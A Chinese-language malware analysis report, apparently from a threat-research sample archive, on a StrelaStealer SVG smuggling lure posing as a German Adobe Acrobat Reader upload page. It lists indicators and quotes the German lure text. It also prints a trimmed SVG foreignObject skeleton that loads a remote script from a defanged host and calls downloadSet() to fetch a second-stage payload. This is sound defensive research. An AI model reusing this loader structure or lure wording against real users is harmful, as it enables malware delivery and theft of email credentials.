# [sample] StrelaStealer 德语假 Adobe Acrobat Reader 加载动画 SVG 走私样本（VRE581245_2.svg · 25f589f3）

* **攻击类型**：Web SVG `<foreignObject>` 走私投递 · 冒充 `Adobe Acrobat Reader` 德语文档上传进度条动画、外链脚本加载及调用 `downloadSet()` 触发下载
* **活跃时间与地区**：2025-07-03 首次捕获 · 面向欧洲德语区用户（前端界面为德语）；受害规模与涉案金额未在原始样本档案中披露
* **涉事软件与样本**：
  * **诱饵样本文件名与体积**：`VRE581245_2.svg`（SVG 矢量文档，体积 `15,525` 字节，明文未加密）
  * **仿冒品牌**：`Adobe Acrobat Reader`（内嵌 Base64 PNG Adobe 红色图标与矢量背景插图，版权伪造 `Copyright © 2025 Adobe. All rights reserved.`）
  * **恶意家族与情报标签**：`StrelaStealer-ForeignObject-SVG`（MalwareBazaar 标签：`StrelaStealer`）
  * **外链脚本与字体接口**：`hxxps://zhaolearning[.]com/?u=script`；`hxxps://fonts[.]googleapis[.]com/css2?family=Inter:ital,opsz,wght@0,14..32,100..900;1,14..32,100..900&display=swap`
  * **SHA-256**：`25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer-ForeignObject-SVG_25f589f33d49_25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer-ForeignObject-SVG_25f589f33d496b5c.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：编号化 SVG 附件投递与安全策略绕过

* **行为序列与强迫交互**：
  1. 攻击者投递以编号样式命名的矢量图附件 `VRE581245_2.svg`（MalwareBazaar 关联文件名），利用 `.svg` 格式规避仅阻断 `.html` 走私附件的传统邮件检查策略。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文话术。

#### 阶段 2：`<foreignObject>` 渲染德语假 Adobe Acrobat Reader 加载进度页

* **行为序列与强迫交互**：
  1. 受害者双击打开 `.svg` 文件后，默认浏览器渲染 `<foreignObject>` 内的 XHTML 页面：加载 `Inter` 字体与内联 Base64 背景矢量插图，左上角展示内联 Base64 红色 `Adobe Acrobat Reader` 图标，底部伪造 `Copyright © 2025 Adobe. All rights reserved.` 声明。
  2. 页面同步运行约 9 秒的 `setInterval` 红色进度条动画（`#loading` 宽度从 `10%` 每 `100` 毫秒递增 `1%` 至 `100%`），最初展示等待上传提示 `#wait`；进度达到 `100%` 后隐藏 `#wait`，展示 `#loaded` 区块及蓝色按钮 `"Öffnen Sie Ihre Datei"`（`#dlBtn`），营造文档已就绪待打开的交互节奏。
* **真实诱骗原话 / 界面文案**：

> **【SVG `<foreignObject>` 仿 Adobe Acrobat Reader 德语界面文案（提取自本地 SVG 源码）】**
> * `"Adobe Acrobat Reader"`（英语，品牌标识：“Adobe Acrobat Reader”）
> * `"Bitte warten Sie, Ihr Dokument wird hochgeladen..."`（德语，进度条上方初始提示 `#wait`：“请稍候，您的文档正在上传……”）
> * `"Ihr Dokument wurde hochgeladen."`（德语，进度条完成后提示 `#loaded`：“您的文档已上传。”）
> * `"Öffnen Sie Ihre Datei"`（德语，蓝色操作按钮 `#dlBtn`：“打开您的文件”）
> * `"Copyright © 2025 Adobe. All rights reserved."`（英语，底部伪造版权声明：“Copyright © 2025 Adobe. All rights reserved.”）

#### 阶段 3：同步加载远端 `?u=script` 并调用 `downloadSet()`

* **行为序列与强迫交互**：
  1. XHTML `<body>` 头部优先执行 `<script src="hxxps://zhaolearning[.]com/?u=script"></script>` 拉取远端脚本逻辑。
  2. 在进度条内联 `<script>` 首行（第 75 行）立即调用 `downloadSet();`，由远端下发的脚本接管 `#dlBtn` 点击事件或自动触发二阶段文件下载。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（下载动作由外部加载的 `downloadSet()` 在脚本层完成）。

#### 阶段 4：下游 `StrelaStealer` 载荷投递与静态边界

* **行为序列与强迫交互**：
  1. 受害者点击 `"Öffnen Sie Ihre Datei"` 或被自动触发下载后，落地运行二阶段压缩包/DLL 载荷，部署 `StrelaStealer` 窃取 Outlook 与 Thunderbird 等邮箱客户端账号密码（依据 MalwareBazaar 情报归属）。
  2. 静态边界说明：本地 `15,525` 字节 `.svg` 实样为明文（未加密、未加壳），不含 `<form>` 或 `<input type="password">` 控件，确认源码第 75 行存在 `downloadSet();` 调用；但 `downloadSet()` 具体函数体与最终载荷由外部 `zhaolearning[.]com/?u=script` 下发，未包含在当前单文件样本中。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（远端 `?u=script` 响应及二阶段载荷未包含在本地样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **`<foreignObject>` 外链加载与 `downloadSet()` 触发结构**：
  * SVG 内嵌 XHTML 载入外部脚本后，先展示高仿 Adobe Acrobat Reader 进度条 UI 降低用户警觉，再于内联脚本中调用远端定义的 `downloadSet()`：
```xml
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <script src="hxxps://zhaolearning[.]com/?u=script"></script>
      <!-- 省略：@import Inter 字体、Base64 SVG 背景插图与 Base64 PNG Adobe 图标 -->
      <div id="wait">Bitte warten Sie, Ihr Dokument wird hochgeladen...</div>
      <div id="loaded" style="display: none;">
        Ihr Dokument wurde hochgeladen.
        <a id="dlBtn">Öffnen Sie Ihre Datei</a>
      </div>
      <script>
        downloadSet(); // 第 75 行调用远端脚本定义函数
        // setInterval 每 100ms 递增 #loading 宽度至 100% 后切换显示 #loaded
      </script>
    </body>
  </foreignObject>
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 SVG 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`StrelaStealer-ForeignObject-SVG`；关联文件名 `VRE581245_2.svg`；标签 `StrelaStealer`）
  * **SHA-256**：`25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/StrelaStealer-ForeignObject-SVG_25f589f33d49_25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/StrelaStealer-ForeignObject-SVG_25f589f33d496b5c.svg`
  * **本地历史归档样本路径**：[25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/25f589f33d496b5c/25f589f33d496b5c405bf6cb415ed57db99066eb041d712930fe7d0714cb0484.svg)
